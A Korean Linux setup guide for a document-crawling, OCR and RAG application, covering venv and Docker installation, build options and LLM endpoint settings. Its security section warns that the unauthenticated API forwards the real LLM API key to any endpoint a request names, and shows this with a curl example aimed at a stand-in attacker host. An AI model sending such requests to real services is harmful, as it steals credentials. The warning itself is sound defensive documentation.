# Linux 환경 구축 (Rocky Linux / Ubuntu)

네이티브(venv)와 컨테이너 두 가지를 모두 지원한다. 수집·OCR·색인처럼 오래 도는 작업은
네이티브가 다루기 쉽고, 배포·재현에는 컨테이너가 낫다.

검증 환경:

아래 테스트 3건은 초기 환경 구축 시점의 기록이다. 최신 네이티브 단위·API 테스트는
**69건 통과**이며 [통합 작업 내역](work-log-20261011.md)에 기록했다.
추가된 GPU 모델 런타임과 웹 버전 관리 기능을 컨테이너 두 환경에서 다시 검증한 것은 아니다.

| | OS | Python | 상태 |
|---|---|---|---|
| 네이티브 | Rocky Linux 8.10 | 3.12.13 | 확인 — 단위 테스트 3건, e2e 수집, 웹 UI |
| 컨테이너 | Ubuntu 26.04.1 LTS (`Dockerfile`) | 3.14.4 | 확인 — 동일 |
| 컨테이너 | Rocky Linux 9.8 (`Dockerfile.rocky`) | 3.12.15 | 확인 — 동일 |

---

## 1. 네이티브 (권장: 작업용)

```bash
./scripts/setup-linux.sh          # OS 패키지 + venv + Playwright Chromium
./scripts/run.sh                  # http://127.0.0.1:8000
```

옵션:

| 옵션 | 뜻 |
|---|---|
| `--no-os` | OS 패키지 생략 (sudo 가 없는 환경) |
| `--no-browser` | Chromium 생략 (수집을 안 할 때, 약 400MB 절약) |
| `--libreoffice` | HWP/Office → PDF 변환 설치 (약 1GB) |
| `--no-dev` | pytest/reportlab 제외 |

스크립트가 하는 일:

1. `/etc/os-release` 로 rhel/debian 계열을 판별한다.
2. **Python 3.11+ 를 고른다.** Rocky 8 의 기본 `python3` 는 3.6 이라 코드의 `X | None`,
   `dict |`, `str.removeprefix` 에서 바로 깨진다. 없으면 `python3.12` 를 설치한다.
3. Chromium 이 요구하는 공유 라이브러리를 깐다. Playwright 의 `install --with-deps` 는
   rhel 계열을 지원하지 않으므로, Chromium 바이너리의 `ldd` 출력을 `rpm -qf` 로 역산한
   목록을 쓴다. 한글 렌더링용 Noto CJK 폰트도 포함한다.
4. `.venv` 를 만들고 `requirements*.txt` 의 고정 버전을 설치한다.
5. Chromium 을 내려받고 **실제로 띄워 본다**(라이브러리 누락을 설치 시점에 잡는다).
6. `.env` 가 없으면 `.env.example` 에서 만든다.
7. 모듈 import, Kiwi 형태소 분석기, 단위 테스트로 검증한다.

### Rocky Linux 메모

- `python3` 를 3.12 로 바꾸지 않는다. OS 도구(dnf 등)가 기본 python3 에 묶여 있다.
  `.venv` 안에서만 3.12 를 쓴다.
- Playwright 는 `your OS is not officially supported` 경고와 함께 ubuntu24.04 대체 빌드를
  내려받는다. 위 라이브러리가 깔려 있으면 정상 동작한다 — Rocky 8.10 에서 확인했다.
- Chromium 실행이 실패하면 무엇이 빠졌는지 직접 확인한다:
  ```bash
  ldd $(ls ~/.cache/ms-playwright/chromium-*/chrome-linux*/chrome | head -1) | grep 'not found'
  ```

---

## 2. 컨테이너

```bash
./scripts/docker.sh up -d app                         # Ubuntu 26.04, :8000
./scripts/docker.sh --profile rocky up -d app-rocky    # Rocky 9,      :8001
./scripts/docker.sh logs -f app
./scripts/docker.sh down
```

파이프라인 단계는 일회성 컨테이너로 돌린다.

```bash
./scripts/docker.sh stop app                           # Qdrant 잠금 때문에 서버를 먼저 내린다
./scripts/docker.sh run --rm app python ocr_scanned.py --concurrency 8
./scripts/docker.sh run --rm app python dataset_builder.py
./scripts/docker.sh run --rm app python figure_enricher.py --tables --captioned-figures
./scripts/docker.sh run --rm app python rag_index.py build
./scripts/docker.sh start app
```

### `scripts/docker.sh` 를 거치는 이유

`docker compose` 를 직접 쓰면 두 가지가 걸린다. 래퍼가 둘 다 처리한다.

1. **bind mount 쓰기 권한.** 이미지는 uid 10001 로 돌지만 `data/`·`dataset/`·`vectordb/` 는
   호스트 사용자 소유다. uid 가 다르면 `Permission denied` 가 난다. 래퍼가 `APP_UID`/`APP_GID`
   를 호스트 값으로 넘긴다.
2. **root 소유로 생기는 폴더.** compose 는 없는 bind mount 경로를 root 소유로 만든다.
   래퍼가 미리 사용자 소유로 만들어 둔다.

직접 쓸 때는 이렇게 한다.

```bash
mkdir -p data/runs dataset vectordb eval
APP_UID=$(id -u) APP_GID=$(id -g) docker compose up -d app
```

### 빌드 인자

| 인자 | 기본 | 뜻 |
|---|---|---|
| `INSTALL_BROWSER` | `1` | Chromium + X/GTK 라이브러리. 수집을 안 하면 `0` |
| `INSTALL_LIBREOFFICE` | `0` | HWP/Office → PDF 변환 (+약 1GB) |
| `INSTALL_DEV` | `0` | pytest/reportlab. 컨테이너 안에서 `tests/` 를 돌릴 때 `1` |
| `ROCKY_VERSION` | `9` | `Dockerfile.rocky` 전용 |

컨테이너 안에서 테스트:

```bash
docker build -t mndrag:dev --build-arg INSTALL_DEV=1 .
docker run --rm --user "$(id -u):$(id -g)" --security-opt seccomp=unconfined --shm-size=1g \
  mndrag:dev sh -c 'python -m pytest tests/test_core.py -q && python tests/e2e_mock.py'
```

### compose 설정 메모

- `security_opt: seccomp=unconfined` — Chromium 샌드박스가 요구하는 syscall 때문이다.
  `--no-sandbox` 로 샌드박스를 끄는 것보다 안전하다.
- `shm_size: 1gb` — 기본 64MB 로는 큰 페이지에서 Chromium 탭이 죽는다.
- `ports: 127.0.0.1:8000:8000` — **앱에 인증이 없다.** 외부에 열려면 앞에 인증 프록시를 둔다.
- `HOME=/tmp`, `XDG_CACHE_HOME=/tmp/.cache` — 호스트 uid 가 `/etc/passwd` 에 없을 때
  홈 디렉터리가 비는 것을 막는다. Playwright 브라우저는 `/opt/ms-playwright` 에 둬서
  어떤 uid 로도 읽을 수 있다.
- 산출물은 전부 bind mount 로 호스트에 둔다. 이미지에 데이터를 넣지 않는다
  (`.dockerignore` 가 `data/`·`dataset/`·`vectordb/`·`eval/` 를 빌드 컨텍스트에서 뺀다).

---

## 3. LLM 엔드포인트

수집(crawler)은 LLM 없이 동작한다. 그 외는 모두 `.env` 의 엔드포인트가 필요하다.

**2×RTX 4090 로컬 OCR**은 [handoff-gpu.md 4절](handoff-gpu.md#4-gpu로-빨라질-수-있는-부분)을
따른다. OCR만 `OCR_ENDPOINTS`/`OCR_MODEL`/`OCR_API_KEY`로 분리 설정할 수 있다.
그 가이드는 호스트에서 OCR 클라이언트와 두 vLLM 서버를 실행하는 구성이다.
기존 앱 Docker 이미지는 GPU 모델 서빙 환경을 포함하지 않는다.

```bash
LLM_API_KEY=...
LLM_ENDPOINT=https://endpoint.access.furiosa.dev/v1      # 기본값
LLM_MODEL=furiosa-ai/gpt-oss-120b
```

변수 이름을 정확히 쓴다. `models.py` 는 `LLM_ENDPOINT` / `LLM_MODEL` 만 읽는다
(`os.getenv("LLM_ENDPOINT")`). `DEFAULT_LLM_ENDPOINT` 처럼 접두사를 붙여 쓰면
**조용히 무시되고** 코드의 기본값이 쓰인다 — 로컬 서빙으로 바꿀 때 가장 걸리기 쉬운 지점이다.
적용됐는지 확인하는 방법:

```bash
.venv/bin/python -c "import models; print(models.DEFAULT_LLM_ENDPOINT, models.DEFAULT_LLM_MODEL)"
```

컨테이너에서 **호스트에 띄운 모델 서버**를 가리킬 때는 `localhost` 가 아니라
`host.docker.internal` 을 쓴다(compose 에 `extra_hosts` 로 매핑해 뒀다).

```bash
LLM_ENDPOINT=http://host.docker.internal:8000/v1
```

단, `LLM_ENDPOINT` 를 바꿔도 **모델 이름은 코드에 상수로 박혀 있다**
(`rag_index.py` 의 `EMBED_MODEL`/`RERANK_MODEL`, `rag_answer.py` 의 `TEXT_MODEL`/`TREND_MODEL`/`VLM_MODEL`,
`figure_enricher.py`·`rag_eval.py` 의 `VLM_MODEL`/`GEN_MODEL`). OCR의 모델은 `OCR_MODEL` 또는
`ocr_scanned.py --model`로 설정할 수 있다.
로컬 서빙으로 바꾸려면 서버 쪽 모델 이름을 이 상수와 맞추거나, 상수를 환경변수로 빼야 한다
(`docs/handoff-gpu.md` 의 할 일 4번).

---

## 4. 노출 범위 (읽고 넘어갈 것)

**앱을 127.0.0.1 밖으로 열지 않는다.** 인증이 없는데다 `/api/llm/test` 와
`/api/jobs/start`(`use_llm=true`)는 **요청 본문으로 받은 endpoint** 로 `.env` 의
`LLM_API_KEY` 를 `Authorization: Bearer` 로 보낸다. `api_key` 를 비워 보내면
`models.py` 의 `__post_init__` / `app.py` 의 `req.api_key or DEFAULT_LLM_API_KEY` 가
실제 키로 채운다. 즉 아무나 아래 한 줄로 키를 자기 서버로 빼낼 수 있다.

```bash
curl -X POST http://<host>:8000/api/llm/test \
  -H 'Content-Type: application/json' \
  -d '{"endpoint":"http://attacker.example/v1","model":"x"}'
# → attacker.example 가 Authorization: Bearer <실제 LLM_API_KEY> 를 받는다
```

같은 엔드포인트가 SSRF 통로이기도 하다. `start_url` 은 서버 쪽 헤드리스 브라우저가
그대로 열고, `output_root` 는 컨테이너/서비스 계정이 쓸 수 있는 아무 경로나 받는다.

그래서 기본값을 이렇게 잡아 뒀다.

- `scripts/run.sh` → `127.0.0.1` 바인드. `--host 0.0.0.0` 을 주면 경고한다.
- `docker-compose.yml` → `ports: 127.0.0.1:8000:8000`.
- `app.py` 를 `python app.py` 로 직접 띄우면 **`0.0.0.0` 바인드다**(`app.py` 맨 아래).
  `scripts/run.sh` 를 쓰는 편이 안전하다.

공유 장비나 사내망에 올려야 하면 앞에 인증 프록시를 두고, 그 전에 위 두 경로가
요청받은 endpoint 에 기본 키를 쓰지 않도록 고친다(비어 있으면 거부).

## 5. 알려진 제약

- **Qdrant 로컬 모드는 한 프로세스만** `vectordb/` 를 연다. 웹 서버가 떠 있는 동안
  `rag_index.py build` / `rag_eval.py` 를 같이 돌릴 수 없다. 서버를 먼저 내린다.
  `scripts/run.sh` 가 색인 프로세스가 떠 있으면 경고한다.
- **`dataset/vlm/*.json` 의 `image_path` 가 절대 경로**다. Windows 에서 만든 데이터를
  옮겨 왔으면 경로를 다시 써야 도표 이미지를 찾는다 — `docs/handoff-gpu.md` 1절의 한 줄 명령.
- 구형 `.hwp` 직접 텍스트 추출은 `hwp5txt`(pyhwp)가 있을 때만 된다. Python 3.12+ 호환이
  보장되지 않아 자동 설치하지 않는다. 없어도 원본 다운로드는 되고, LibreOffice 가 열 수 있으면
  변환된 PDF 에서 추출한다.
